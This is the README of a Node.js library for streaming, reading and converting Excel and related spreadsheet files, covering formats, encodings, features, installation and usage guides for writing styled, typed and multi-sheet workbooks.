<p align="center"><img src="https://raw.githubusercontent.com/faber-eng/xlsx-tools/main/assets/logo.svg" width="96" alt="xlsx-tools logo"></p>

# @faber-eng/xlsx-tools

Write, read and convert Excel files in Node.js and Bun, with flat memory. The reader and the conversions have [default limits](#read-files-from-users) against hostile files.

[Install](#install) · [Quick start](#quick-start) · [Guides](#guides) · [Reference](#reference) · [Limits](#limits) · [Performance](#performance) · [Docs](https://xlsx-tools.faberengineering.tech/docs/) · [Changelog](https://github.com/faber-eng/xlsx-tools/blob/main/CHANGELOG.md) · [Go version](https://github.com/faber-eng/xlsx-tools-go)

## Capabilities

| Capability | What it does | Main functions |
|---|---|---|
| Write | Makes `.xlsx` files from HTML tables, rows or objects. It writes one row batch at a time with flat memory. | `createXlsxWriter`, `convert` |
| Read | Reads `.xlsx`, `.xls`, `.ods`, and the HTML, XML and text files with an `.xls` name, also in Shift_JIS, GBK, Big5, EUC-KR, ISO-8859-2, ISO-8859-15, KOI8-R and other encodings. It gives one row at a time. | `readRows`, `readObjects`, `openWorkbook` |
| Convert | Streams a workbook file to CSV, JSON or NDJSON. Streams CSV or JSON to `.xlsx`. Copies one sheet of any workbook file to `.xlsx`. | `xlsxToCsv`, `xlsxToJson`, `csvToXlsx`, `jsonToXlsx`, `xlsToXlsx` |
| Fill a template | Opens a styled `.xlsx` or `.xltx` file with `{{key}}` cells, writes your rows into the marked row, and keeps everything else. The rows below move down, and the formulas, charts and tables follow. | `openTemplate` |
| Write CSV | Streams rows to a CSV file or a `Writable` with flat memory. It follows RFC 4180, writes the UTF-8 byte order mark and guards against CSV injection. | `createCsvWriter` |
| Command line | Converts files and lists the sheets of a file in a terminal. You write no code. | `xlsx-tools convert`, `xlsx-tools sheets` |

## Supported formats

"Convert from" means that the format is the input of a conversion. "Convert to" means that the format is the output of a conversion.

| Format | File names | Read | Write | Convert from | Convert to | Notes |
|---|---|---|---|---|---|---|
| Excel workbook (Office Open XML) | `.xlsx` | Yes | Yes | To CSV, JSON, NDJSON | From CSV, JSON, NDJSON, `.xls`, `.ods`, HTML, SpreadsheetML, tab text | The reader opens a file with a password. The writer can set one. |
| Excel 97-2003 (BIFF8) | `.xls` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | 65,536 rows and 256 columns in each sheet. The reader opens a file with an RC4 password. Excel 5.0, 95 and 2.x to 4.x files cause `UNSUPPORTED`. |
| OpenDocument spreadsheet (LibreOffice) | `.ods`, `.ots` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | Results of formulas only. A file with a password causes `ENCRYPTED`. |
| HTML table | `.html`, `.htm`, or `.xls` | Yes. One sheet for each `<table>`. | The input of the writer | To CSV, JSON, NDJSON, `.xlsx` | No | The writer takes HTML rows as input. It does not write an HTML file. |
| SpreadsheetML 2003 (Excel "XML Spreadsheet 2003") | `.xml` or `.xls` | Yes | No | To CSV, JSON, NDJSON, `.xlsx` | No | Formula text with `formulas: true`. |
| Tab-separated text (Excel "Unicode Text", SAP) | `.xls`, `.tsv` | Yes, one sheet | No | To CSV, JSON, NDJSON, `.xlsx` | Yes (command line `.tsv`: CSV with a tab) | Use `--from xls` for a `.txt` file. |
| CSV | `.csv` | No. The reader gives `UNSUPPORTED` with a hint for `csvToXlsx`. | No | To `.xlsx` | From any workbook file | CSV to JSON is not supported. Convert to `.xlsx` first. |
| JSON array | `.json` | No | No | To `.xlsx` | From any workbook file | UTF-8 only. |
| NDJSON (JSON Lines) | `.ndjson`, `.jsonl` | No | No | To `.xlsx` | From any workbook file | UTF-8 only. |

**The reader finds the format from the first bytes, not from the file name.** A file with the wrong extension works. This is the reason that bank and SAP `.xls` files work. See [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text) for the detection order.

Not supported: `.xlsb`, `.fods`, Excel 5.0/95 and older `.xls` files, and the write of `.xls`, `.ods`, HTML or XML files. Also not supported: `.ods` files with a password, and XOR obfuscation in old `.xls` files. See [Write a file with a password](#write-a-file-with-a-password) and [Read a file with a password](#read-a-file-with-a-password).

### Text encodings

The reader decodes HTML, SpreadsheetML and tab-separated text in these encodings. `csvToXlsx` decodes CSV in the same encodings. The decoders follow the WHATWG Encoding Standard. All 28 single-byte encodings of the standard work. They are the rows from windows-1252 to x-mac-cyrillic.

| Encoding | Used for | Example labels |
|---|---|---|
| UTF-8 | Default for most files | `utf-8`, `utf8` |
| UTF-16 LE and BE | Excel "Unicode Text" | `utf-16`, `utf-16le`, `utf16le`, `utf-16be` |
| windows-1252 | Western Europe | `windows-1252`, `latin1`, `iso-8859-1`, `us-ascii`, `cp1252` |
| windows-1250 | Central Europe | `windows-1250`, `cp1250` |
| windows-1251 | Cyrillic | `windows-1251`, `cp1251` |
| ISO-8859-2 | Central Europe | `iso-8859-2`, `latin2`, `l2` |
| ISO-8859-3 | South Europe | `iso-8859-3`, `latin3`, `l3` |
| ISO-8859-4 | North Europe | `iso-8859-4`, `latin4`, `l4` |
| ISO-8859-5 | Cyrillic | `iso-8859-5`, `cyrillic` |
| ISO-8859-6 | Arabic | `iso-8859-6`, `arabic`, `asmo-708` |
| ISO-8859-7 | Greek | `iso-8859-7`, `greek`, `elot_928` |
| ISO-8859-8 | Hebrew, visual order | `iso-8859-8`, `hebrew`, `visual` |
| ISO-8859-8-I | Hebrew, logical order | `iso-8859-8-i`, `logical` |
| ISO-8859-10 | Nordic | `iso-8859-10`, `latin6`, `l6` |
| ISO-8859-13 | Baltic | `iso-8859-13`, `iso885913` |
| ISO-8859-14 | Celtic | `iso-8859-14`, `iso885914` |
| ISO-8859-15 | Western Europe with the euro sign | `iso-8859-15`, `l9`, `csisolatin9`, `iso885915` |
| ISO-8859-16 | South-East Europe | `iso-8859-16` |
| windows-1253 | Greek | `windows-1253`, `cp1253` |
| windows-1254 | Turkish (also ISO-8859-9) | `windows-1254`, `iso-8859-9`, `latin5`, `cp1254` |
| windows-1255 | Hebrew | `windows-1255`, `cp1255` |
| windows-1256 | Arabic | `windows-1256`, `cp1256` |
| windows-1257 | Baltic | `windows-1257`, `cp1257` |
| windows-1258 | Vietnamese | `windows-1258`, `cp1258` |
| windows-874 | Thai (also TIS-620 and ISO-8859-11) | `windows-874`, `tis-620`, `iso-8859-11`, `dos-874` |
| IBM866 | Cyrillic, DOS | `ibm866`, `cp866`, `866` |
| KOI8-R | Russian | `koi8-r`, `koi8`, `koi8_r` |
| KOI8-U | Ukrainian | `koi8-u`, `koi8-ru` |
| macintosh | Mac Roman | `macintosh`, `mac`, `x-mac-roman` |
| x-mac-cyrillic | Mac Cyrillic | `x-mac-cyrillic`, `x-mac-ukrainian` |
| Shift_JIS | Japanese | `shift_jis`, `sjis`, `windows-31j`, `ms932`, `cp932` |
| EUC-JP | Japanese | `euc-jp` |
| GBK | Simplified Chinese | `gbk`, `gb2312`, `x-gbk`, `cp936` |
| GB18030 | Chinese, all of Unicode | `gb18030` |
| Big5 | Traditional Chinese | `big5`, `big5-hkscs`, `cn-big5`, `cp950` |
| EUC-KR | Korean | `euc-kr`, `windows-949`, `ks_c_5601-1987`, `cp949` |

- **Labels.** Each WHATWG label of these encodings works, in any case, with spaces at the start and the end. The names `utf8`, `utf16le`, `cp932`, `cp936`, `cp949` and `cp950` work too, although they are not WHATWG labels.
- **Order.** A byte order mark wins. Then the `encoding` option. Then the `<meta charset>` of HTML or the `encoding` of the XML declaration. Then the sniff of the bytes. A tab-separated file has no declaration, so set `encoding` for it.
- **Bad bytes.** A byte that the encoding cannot decode becomes U+FFFD. It is never an error.
- **Not supported.** `iso-2022-jp`, `x-user-defined`, the `replacement` encoding, UTF-32 and all other encodings are not supported. A file that declares one of them causes `UNSUPPORTED`. The `encoding` option with one of them, or with an unknown label, causes `TypeError`. There are no output encodings: CSV and JSON output is UTF-8.

| Input | Encodings |
|---|---|
| HTML, SpreadsheetML, tab-separated text (reader) | All encodings of the table. Set `encoding`, or let the reader use the declaration. |
| CSV (`csvToXlsx`) | All encodings of the table. The default is `'utf8'`. A byte order mark wins over `encoding`. |
| JSON, NDJSON (`jsonToXlsx`) | UTF-8. |
| CSV, JSON output | UTF-8. `bom: true` adds the byte order mark for Excel. |

See [Read a file in another encoding](#read-a-file-in-another-encoding) and [From CSV to .xlsx](#from-csv-to-xlsx).

## Features

| Feature | Write | Read | Key facts | Link |
|---|---|---|---|---|
| Streaming with flat memory | Yes | Yes | 1,000,000 rows, 1 CPU: write 12.0 s and 123 MB, read 11.6 s and 154 MB (Node.js 26). The tests write and read 1,000,000 rows with a 48 MB JavaScript heap. | [Performance](#performance) |
| Cell types | Numbers, dates, true/false: declare them in the header, or give typed values | `string`, `number`, `boolean`, `Date`, `null` | Values are text by default. Dates before 1900-03-01 stay text. | [Numbers and dates](#numbers-and-dates) |
| Styles from CSS | Yes | No | Background, color, font size and weight, alignment, borders, wrap. 65,490 different styles in each file. | [Styles](#styles) |
| Rich text | `richText()`, or HTML with `richText: true` | The plain text | Bold, italic, underline, strikethrough, color, size, superscript and subscript. 1,024 runs in a cell. | [Rich text](#rich-text) |
| Comments | `comment()`, or HTML with `data-comment` | No | The notes of Excel, with an author and a box size. 65,536 in each workbook. | [Comments](#comments) |
| Merged cells | Yes, from `colspan` and `rowspan` | No | 1,048,576 in each sheet. A `rowspan` continues across batches. | [Merged cells](#merged-cells) |
| Formulas | Yes, also array formulas | Yes, with `formulas: true` (`.xlsx`, SpreadsheetML) | 8,192 characters. The library does not calculate formulas. | [Read formulas](#read-formulas) |
| Links | Yes (`HYPERLINK` formula) | The cell text | `http`, `https`, `mailto`, `ftp`, `file`, `#Sheet!A1`. 255 characters. | [Formulas, links and dropdown lists](#formulas-links-and-dropdown-lists) |
| Dropdown lists | Yes, items or a formula | No | 255 characters of items, or `listFormula`. | [Formulas, links and dropdown lists](#formulas-links-and-dropdown-lists) |
| Pictures | PNG, JPEG, GIF | Ignored | In a cell or on the sheet. 16 MiB for each picture. 100,000 in each workbook. | [Pictures](#pictures) |
| Charts | Column, bar, line, pie | Ignored | 255 series. 64 charts on a sheet. No cached values. | [Charts](#charts) |
| Templates | Fill a marked row of a styled file, single values, several areas, totals above the rows | No | Charts, pictures, tables and formulas stay. The memory does not grow with the rows. | [Fill a template](#fill-a-template) |
| Many sheets | Yes, any tab order, also hidden sheets (`state`) | Yes, by name or index, with `state` | You write one sheet at a time. | [More than one sheet](#more-than-one-sheet) |
| Sheet layout | Freeze rows, filter buttons, column widths, wrap, row height | No | The writer calculates widths from the first 1,000 rows. | [Sheet layout](#sheet-layout) |
| Sheet protection | Yes, with an optional password, allowed actions and unlocked cells | No | It stops an accident. It is not security. | [Protect a sheet](#protect-a-sheet) |
| Conditional formats | Cell value rules, color scales, data bars | No | 1,000 in each sheet. Open ranges such as `C2:C`. | [Conditional formats](#conditional-formats) |
| Column width | Calculated from the content: wide characters count 2, the longest line, the text of the number format, the font size. A `colspan` cell does not count. `autoWidth: false` turns it off. `maxColumnWidth` sets the maximum. | No | 10 to 50 characters by default. Fixed widths always win. | [Column widths](#column-widths) |
| Objects | `writeObjects` | `readObjects` | The keys come from the header row. | [Write objects](#write-objects) |
| Small sheet in an array | No | `readRows(...).toArray()`, `readObjects(...).toArray()` | The whole sheet stays in memory. 100,000 rows by default (`maxRows`). | [Collect a small sheet with toArray](#collect-a-small-sheet-with-toarray) |
| Outputs | A file, any `Writable` (HTTP response, S3), a `Buffer` | | | [Write a large table](#write-a-large-table) |
| Limits for files from users | `maxCells` | `maxSourceBytes`, `maxUncompressedBytes`, `maxTextChars`, `maxCells`, `maxHtmlCells` (HTML input), `maxOutputBytes` (CSV and JSON) | The limits of text, cells and output have high defaults. Set low values on a server. | [Read files from users](#read-files-from-users) |

Not supported: formula calculation, threaded comments, the read of comments, pivot tables, the browser. Of the conditional formats of Excel, only three types are supported. Also not supported: protection of the workbook structure, protected ranges and hidden formulas.

## Runtimes

| Item | Value |
|---|---|
| Runtime | Node.js 22 or later (`engines`: `node >=22`). Bun. |
| Tested in CI | Node.js 22, 24 and 26, and Bun, on Ubuntu and Windows. Node.js 24 and Bun on macOS (Apple silicon). |
| Dependencies | None. The package has no runtime dependencies. |
| Package | A CommonJS build with TypeScript types. `import` and `require` both work. |
| Not supported | The browser. |

## Install

```sh
npm install @faber-eng/xlsx-tools
bun add @faber-eng/xlsx-tools
pnpm add @faber-eng/xlsx-tools
yarn add @faber-eng/xlsx-tools
```

To run the command line tool with no install, see [Command line](#command-line):

```sh
npx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
```

## Quick start

### Write

Use `convert` when the full table is in one HTML string.

```ts
import { convert } from '@faber-eng/xlsx-tools'

await convert(`
    <table>
        <tr><th>Name</th><th>Score</th></tr>
        <tr><td>Alice</td><td>95</td></tr>
    </table>`, 'scores.xlsx')
```

For a large table from a database, see [Write a large table](#write-a-large-table).

### Read

The reader gives one row at a time. Memory does not grow with the number of rows.

```ts
import { readRows, readObjects } from '@faber-eng/xlsx-tools'

for await (const row of readRows('orders.xlsx')) {
    console.log(row.number, row.values)    // an array of cell values
}

for await (const order of readObjects('orders.xlsx', { sheet: 'Orders' })) {
    console.log(order.SKU, order.Quantity) // the keys come from the header row
}
```

`for await` gives one row at a time, so memory stays flat. For a small sheet, use `.toArray()`. It gives all rows in one array. Example:

```ts
const products = await readObjects('orders.xlsx', { sheet: 'Products' }).toArray()
const rows = await readRows('orders.xlsx', { sheet: 'Products' }).toArray({ maxRows: 5000 })
```

`.toArray()` keeps the whole sheet in memory. It stops at 100,000 rows with an `XlsxReadError` with the code `LIMIT`. Set `maxRows` to change the limit. To use a small sheet as a lookup table for a large sheet, see [A small lookup sheet and a large data sheet](#a-small-lookup-sheet-and-a-large-data-sheet).

### Convert

```ts
import { xlsxToCsv, xlsToXlsx } from '@faber-eng/xlsx-tools'

await xlsxToCsv('orders.xlsx', 'orders.csv')
await xlsToXlsx('old.xls', 'new.xlsx')
```

```sh
npx @faber-eng/xlsx-tools convert orders.xlsx orders.csv
```

The examples use `import`. `require('@faber-eng/xlsx-tools')` gives the same functions.

## Examples

The [`examples/`](https://github.com/faber-eng/xlsx-tools/tree/main/examples) folder has examples that you can run. Each example reads rows in pages, as from a database.

| Example | What it shows |
|---|---|
| [01-flat-table](https://github.com/faber-eng/xlsx-tools/tree/main/examples/01-flat-table) | A simple table. Colors from the data. Escaping. |
| [02-multi-level-header](https://github.com/faber-eng/xlsx-tools/tree/main/examples/02-multi-level-header) | A header with two levels, made with `colspan` and `rowspan`. |
| [03-grouped-rowspan](https://github.com/faber-eng/xlsx-tools/tree/main/examples/03-grouped-rowspan) | Orders with their lines. One merged cell for each order. |
| [04-large-export](https://github.com/faber-eng/xlsx-tools/tree/main/examples/04-large-export) | 1,000,000 rows. |
| [05-outputs](https://github.com/faber-eng/xlsx-tools/tree/main/examples/05-outputs) | A file, an HTTP response, a buffer, and Amazon S3. |
| [06-multiple-sheets](https://github.com/faber-eng/xlsx-tools/tree/main/examples/06-multiple-sheets) | More than one sheet. Tab order. Split large data into sheets. |
| [07-numbers-and-dates](https://github.com/faber-eng/xlsx-tools/tree/main/examples/07-numbers-and-dates) | Number, date and true/false columns with Excel formats. |
| [08-formulas-links-lists](https://github.com/faber-eng/xlsx-tools/tree/main/examples/08-formulas-links-lists) | `writeObjects`, formulas, links and dropdown lists. |
| [09-read-rows](https://github.com/faber-eng/xlsx-tools/tree/main/examples/09-read-rows) | Read an `.xlsx` file row by row with flat memory. |
| [10-convert-csv](https://github.com/faber-eng/xlsx-tools/tree/main/examples/10-convert-csv) | Convert between `.xlsx`, CSV and JSON. |
| [11-images](https://github.com/faber-eng/xlsx-tools/tree/main/examples/11-images) | Pictures in cells and a logo on a sheet. |
| [12-charts](https://github.com/faber-eng/xlsx-tools/tree/main/examples/12-charts) | Column, line and pie charts, also on a summary sheet. |
| [13-merged-header-and-groups](https://github.com/faber-eng/xlsx-tools/tree/main/examples/13-merged-header-and-groups) | A title row, a header with merged cells and groups of order lines. |
| [14-sales-charts](https://github.com/faber-eng/xlsx-tools/tree/main/examples/14-sales-charts) | A column chart and a pie chart on a summary sheet. |
| [15-product-catalog-pictures](https://github.com/faber-eng/xlsx-tools/tree/main/examples/15-product-catalog-pictures) | A photo in each row of a catalog and a logo on the sheet. |
| [16-order-form-with-lists](https://github.com/faber-eng/xlsx-tools/tree/main/examples/16-order-form-with-lists) | Dropdown lists, links, a total formula, a frozen header and a filter. |
| [17-split-across-sheets](https://github.com/faber-eng/xlsx-tools/tree/main/examples/17-split-across-sheets) | Rows that continue on a new sheet at the row limit. |
| [18-xlsx-to-buffer](https://github.com/faber-eng/xlsx-tools/tree/main/examples/18-xlsx-to-buffer) | An `.xlsx` file in a `Buffer`, for e-mail and function responses. |
| [19-import-objects](https://github.com/faber-eng/xlsx-tools/tree/main/examples/19-import-objects) | Read a sheet as objects, check each row and insert in batches. |
| [20-read-bank-export](https://github.com/faber-eng/xlsx-tools/tree/main/examples/20-read-bank-export) | Read an `.xls` export that is HTML, SpreadsheetML or text with tabs. |
| [21-convert-old-xls](https://github.com/faber-eng/xlsx-tools/tree/main/examples/21-convert-old-xls) | Read a binary `.xls` file and convert it to `.xlsx`. |
| [22-list-sheets](https://github.com/faber-eng/xlsx-tools/tree/main/examples/22-list-sheets) | List the sheets, with the state of each sheet. Read a sheet by name or index. |
| [23-formulas-round-trip](https://github.com/faber-eng/xlsx-tools/tree/main/examples/23-formulas-round-trip) | Read formulas, write them again, and remove unsafe formulas. |
| [24-workbook-to-json](https://github.com/faber-eng/xlsx-tools/tree/main/examples/24-workbook-to-json) | Convert a sheet to JSON or NDJSON, also in an HTTP response. |
| [25-json-to-xlsx](https://github.com/faber-eng/xlsx-tools/tree/main/examples/25-json-to-xlsx) | Convert JSON and NDJSON to `.xlsx`, and handle the errors. |
| [26-stop-export-on-timeout](https://github.com/faber-eng/xlsx-tools/tree/main/examples/26-stop-export-on-timeout) | Stop an export with an `AbortSignal` and leave no partial file. |
| [27-web-frameworks](https://github.com/faber-eng/xlsx-tools/tree/main/examples/27-web-frameworks) | Send an `.xlsx` file from Node.js, Express, Fastify, Hono, Next.js and Bun. |
| [28-fill-template](https://github.com/faber-eng/xlsx-tools/tree/main/examples/28-fill-template) | Fill an invoice template: single values, a row of lines, a total below and a total above the lines. |

## Guides

Each guide shows one task. The [Reference](#reference) has every option.

### Write a large table

Use `createXlsxWriter` when the rows come from a database or an API. Send the rows one page at a time.

```ts
import { createXlsxWriter, html } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('orders.xlsx')
try {
    await writer.writeHeader(html`
        <tr style="background-color:#007bff; color:#ffffff; font-weight:bold">
            <th>Order</th><th>Customer</th><th>Amount</th>
        </tr>`)

    for await (const page of db.orderPages()) {
        let rowsHtml = ''
        for (const order of page) {
            rowsHtml += html`<tr><td>${order.id}</td><td>${order.customer}</td><td>${order.amount}</td></tr>`
        }
        await writer.writeChunk(rowsHtml)
    }

    await writer.end()
} catch (error) {
    await writer.abort(error as Error)
    throw error
}
```

How this code works:

1. `html` escapes each value. A customer name such as `Tom & Jerry` or `<b>` stays as text. It does not break the table.
2. `await writer.writeChunk(...)` waits until the file accepts the rows. Then the loop reads the next page. Pages do not collect in memory.
3. `end()` completes the file.
4. If an error occurs, `abort()` removes the new data. An old file at the path does not change.

**Note about streams:** `end()` waits until the reader takes all the data. If the reader stops, for example after an upload fails, `end()` does not resolve. Listen for the upload error and call `abort(error)`.

Outputs:

- A file path.
- A Node.js `Writable`, for example an HTTP response or an Amazon S3 upload stream.
- A `Buffer`, with `convertToBuffer`, for a small table.

See [05-outputs](https://github.com/faber-eng/xlsx-tools/tree/main/examples/05-outputs). See [createXlsxWriter](#createxlsxwriteroutput-options) for the options.

### More than one sheet

`addSheet(name, options?)` completes the open sheet and starts a new sheet.

```ts
const writer = createXlsxWriter('report.xlsx', { sheetName: 'Orders' })
await writer.writeHeader(ordersHeader)
for await (const page of db.orderPages()) {
    await writer.writeChunk(ordersHtml(page))
}

await writer.addSheet('Summary', { position: 0 })
await writer.writeHeader(summaryHeader)
await writer.writeChunk(summaryHtml)

await writer.end()
```

Rules:

- Each sheet has its own header, column widths, merged cells and row limit. All sheets use the same styles.
- Write each sheet completely before you start the next sheet. You cannot go back to an earlier sheet.
- Each sheet name must be different. Upper case and lower case letters count as the same. A name cannot hold a control character, a lone surrogate, U+FFFE or U+FFFF.
- If you call `addSheet` before the first row, it names the first sheet.
- A `rowspan` that is open at `addSheet` stops at the last row of its sheet.
- An error in `addSheet`, for example a name that is already used, stops the export. An old file at the path does not change.
- **Hidden sheets.** Set `state` in `addSheet` to `'hidden'` or `'veryHidden'`. The default is `'visible'`. A hidden sheet shows in the Excel menu "Unhide". A very hidden sheet shows only in the VBA editor. For the first sheet, set `sheetState` in `createXlsxWriter`. The values are the same as the `state` of `sheets` in the reader, so `openWorkbook` reads them back.
- At least one sheet must stay visible. If all sheets are hidden, `end()` throws an `Error`. An old file at the path does not change. When the first tab is not visible, the writer sets `activeTab` and `firstSheet` of the workbook view to the first visible tab. Excel then opens on a visible sheet.
- A hidden sheet is a good place for the data of a chart or for a lookup list. A chart can use the data of a hidden sheet.

To export more than 1,048,576 rows into one file, start a new sheet before the limit. Use `remainingRows`. See [06-multiple-sheets](https://github.com/faber-eng/xlsx-tools/tree/main/examples/06-multiple-sheets).

Options of `addSheet`: see [addSheet](#addsheetname-options).

### Sheet layout

Use these options in `createXlsxWriter` for the first sheet, and in `addSheet` for a new sheet. If you call `addSheet` before the first row, the first sheet keeps the options of `createXlsxWriter` that `addSheet` does not set.

```ts
const writer = createXlsxWriter(output, {
    freezeRows: 1,
    autoFilter: true,
    maxRowHeight: 120,
    columns: [
        { width: 30, verticalAlign: 'top' },
        { width: 40, wrap: false }
    ]
})
```

Options: see [Sheet layout options](#sheet-layout-options).

Row height:

- Without `columns` and `columnWidths`, the row height does not depend on the column width. The writer counts 30 characters for each line. Each line break in the text starts a new line.
- With `columns` or `columnWidths`, the writer uses the width of each column. A text of 100 characters in a column with a width of 20 gets 5 lines. Each line break in the text starts a new line. A column without a width uses the Excel default width of 8.43.
- A cell with `wrap: false`, or with the CSS `white-space: nowrap`, has one line.
- The CSS of a cell has priority over the settings of its column.

#### Column widths

The writer calculates the width of each column that has no fixed width. These rules apply:

- A wide character counts 2: Chinese, Japanese and Korean characters, full-width forms and most emoji (East Asian Width W and F, Unicode 16.0). Other characters count 1. A surrogate pair counts 1.
- A text with line breaks counts its longest line.
- A number counts the text that its number format shows. This is the integer digits, the group separators, the decimals, `%`, the sign, quoted text and the date letters. A number without a format counts 11 characters at most. A format of more than 255 characters counts as General.
- A cell with a font size counts `ceil(length * fontSize / 11)` characters. Bold does not change the width.
- A cell with `colspan` of 2 or more does not count, as in Excel AutoFit. A title over four columns does not make column A wide.
- The width is the longest count plus 2, but not less than 10 and not more than `maxColumnWidth` (50 by default).

```ts
const limited = createXlsxWriter(output, { maxColumnWidth: 30 })
const immediate = createXlsxWriter(output, { autoWidth: false })
const mixed = createXlsxWriter(output, { columnWidths: [8], autoWidth: true })
```

- `autoWidth` without a value: the writer holds back the first rows, calculates the widths, and writes them. A sheet with fixed widths calculates nothing.
- `autoWidth: false`: the writer calculates no width and holds back no rows. The first rows reach the output at once. Fixed widths are still written.
- `autoWidth: true` with fixed widths: the writer writes the fixed widths and calculates the columns that have no fixed width.
- `maxColumnWidth` is a number from 1 to 255. It does not change fixed widths. A value below 10 also sets the minimum width. A bad value is an error.
- The options work in `createXlsxWriter`, `addSheet`, `convert`, `csvToXlsx`, `jsonToXlsx` and `xlsToXlsx`. On the command line, use `--no-auto-width` and `--max-column-width`.

Version 0.24 changed these rules, so the output of a sheet with wide characters, number formats, font sizes or a `colspan` can differ from 0.23. To keep the old widths, set `columnWidths`. See [UPGRADING.md](https://github.com/faber-eng/xlsx-tools/blob/main/UPGRADING.md).

### Numbers and dates

By default, each value is text. To make numbers, dates and true/false values that Excel can calculate with, give the type in the header.

```ts
await writer.writeHeader(html`
    <tr>
        <th>Item</th>
        <th data-type="number" data-format="#,##0.00">Amount</th>
        <th data-type="date" data-format="dd mmm yyyy">Date</th>
        <th data-type="boolean">Paid</th>
    </tr>`)
await writer.writeChunk(html`<tr><td>Laptop</td><td>1299.5</td><td>2026-12-05</td><td>yes</td></tr>`)
```

Excel shows `1,299.50` and `05 Dec 2026`. `SUM`, sorting and date filters work on these cells.

| Attribute | On a header cell (`<th>`) | On a body cell (`<td>`) |
|---|---|---|
| `data-type` | Sets the type of all cells in the column. | Sets the type of this cell. It has priority over the column type. |
| `data-format` | Sets the Excel number format of the column. | Sets the number format of this cell. |
| `data-value` | Not used. | The value for Excel. The text in the cell is only for the web page. |

Types:

| Type | Accepted text | Example |
|---|---|---|
| `number` | `1234.5`, `-3`, `1,299.50` | `<td>1,299.50</td>` |
| `date` | `2026-12-05`, or ISO 8601 with a time | `<td>2026-12-05</td>` |
| `datetime` | `2026-12-05 14:30`, `2026-12-05T14:30:00Z`, `2026-12-05T14:30:00+02:00` | `<td>2026-12-05T14:30:00Z</td>` |
| `boolean` | `true`, `false`, `yes`, `no`, `1`, `0` | `<td>yes</td>` |
| `text` | All text. Use it for IDs such as `007`. | `<td data-type="text">007</td>` |

Rules:

- **Text that does not match the type stays text.** The export does not fail. For example, `n/a` in a number column stays `n/a`.
- **Use `data-value` for formatted text.** For `$1,299.50`, write `<td data-value="1299.5">$1,299.50</td>`.
- **`1.234,5` stays text.** The library reads only `.` as the decimal mark. Put the plain number in `data-value`.
- **A header row** is a row from `writeHeader`, or a row with only `<th>` cells. Header cells keep their own text. A header row after body rows starts new column types, for example in the second table of one `convert` call.
- **`1,234` is the number 1234.** A `,` is a group separator of three digits.
- **Dates before 1 March 1900 stay text.** Excel shows these dates incorrectly. A date after 9999-12-31 23:59:59.999 stays text too. This is also the rule for a `Date`: the cell gets the text `1899-06-01`, or `1899-06-01 10:30:00` with a time, in the `dateTimeZone` of the writer. An invalid `Date` is an empty cell.
- **The writer removes characters that XML cannot hold.** These are control characters other than tab, line feed and carriage return, U+FFFE, U+FFFF, and half of a surrogate pair. The rest of the text stays, and there is no error.
- **An empty text is an empty cell.** The reader gives `null` for it.
- **`NaN` and `Infinity` become the text `NaN` and `Infinity`.** Excel has no number for them. As the result of a formula, the writer leaves them out, but not in a cell of the type `text`.
- **A `Z` or an offset gives the UTC time.** Excel has no time zones. A text that ends in `Z` or has an offset such as `+05:30` becomes the UTC date and time. The cell for `2026-12-05T14:30:00+02:00` holds 12:30. The time zone of the computer has no effect on this value. Text with no `Z` and no offset is the wall-clock time as you write it.
- **Formats** are Excel number formats, for example `0.00%`, `#,##0`, `"Rp" #,##0`, `yyyy-mm-dd hh:mm`. In an attribute, write `"` as `&quot;`. A date without a format gets `yyyy-mm-dd`. A date and time without a format gets `yyyy-mm-dd hh:mm:ss`.

Options: `detectNumbers` and `dateTimeZone`. See [createXlsxWriter](#createxlsxwriteroutput-options).

**Note about `html`:** `html` gives an empty string for `false`, `null` and `undefined`. For a boolean column, write `${paid ? 'yes' : 'no'}`.

With `writeRows`, a `number`, `boolean` or `Date` value gives a number, true/false or date cell. Set the format with `style: { numberFormat: '#,##0.00' }`.

### Styles

Put CSS in the `style` attribute of `<td>`, `<th>` or `<tr>`. A style on `<tr>` applies to all cells in the row. A style on a cell has priority over the style on its row.

| CSS property | Values |
|---|---|
| `background-color`, `background` | `#rgb`, `#rrggbb`, `rgb()`, `rgba()`, color names such as `red` |
| `color` | The same values as `background-color` |
| `font-size` | A size in pixels, for example `14px` |
| `font-weight` | `bold`, `normal`, or a number. 600 or more is bold. |
| `text-align` | `left`, `center`, `right` |
| `border` | For example `1px solid #333333` |
| `border-color` | A color |
| `border-style` | `thin`, `medium`, `thick`, `none`, `solid`, `hidden` |
| `white-space` | `nowrap` and `pre` keep the text on one line. `normal`, `pre-wrap`, `pre-line` and `break-spaces` wrap the text. |
| `vertical-align` | `top`, `middle`, `bottom` |

Classes: `text-left`, `text-center`, `text-right`, `bold`, `font-bold`, `font-normal`, `border-none`.

A cell without a style gets the default style. The default style has these values:

- Font: Calibri, size 11.
- Text: centered, on more than one line when necessary.
- Borders: thin.
- Background: none. Excel shows its gridlines. Set `backgroundColor` to fill a cell. The values `none` and `transparent` also give no fill.

A style object refuses a value that Excel does not know:

- `textAlign` takes `left`, `center`, `right`, `justify`, `fill`, `general`, `centerContinuous` and `distributed`.
- `borderStyle` takes `none`, `thin`, `medium`, `thick`, `hair`, `dotted`, `dashed`, `double`, `dashDot`, `dashDotDot`, `mediumDashed`, `mediumDashDot`, `mediumDashDotDot` and `slantDashDot`.
- `fontSize` takes a number from 1 to 409.

The TypeScript types name only the common values: `left`, `center` and `right` for the text, and `none`, `thin`, `medium` and `thick` for the borders.

The library stores each different style one time. Many cells with the same style do not make the file larger.

Do not make a new color for each row. A file has a limit of different styles. See [Limits](#limits).

### Rich text

A cell can have parts of a text with their own format. For objects, use `richText`. It takes a list of runs.

```ts
import { createXlsxWriter, richText } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('notice.xlsx', { richText: true })
await writer.writeObjects([
    { note: richText([{ text: 'Pay before ' }, { text: 'Friday', bold: true, color: '#c00000' }]) }
])
await writer.writeChunk('<tr><td>H<sub>2</sub>O is <b>cold</b></td></tr>')
await writer.end()
```

You can use `richText` in `writeRows`, `writeObjects`, `writeHeader` and the cells of a template area. The option is not necessary for it.

For HTML, set the option `richText: true`. It is `false` by default, and then the tags change nothing. `createXlsxWriter`, the `convert` functions, `createStreamProcessor` and `createWriter` of a template take it.

| HTML tag | Format |
|---|---|
| `<b>`, `<strong>` | Bold |
| `<i>`, `<em>` | Italic |
| `<u>`, `<ins>` | Underline |
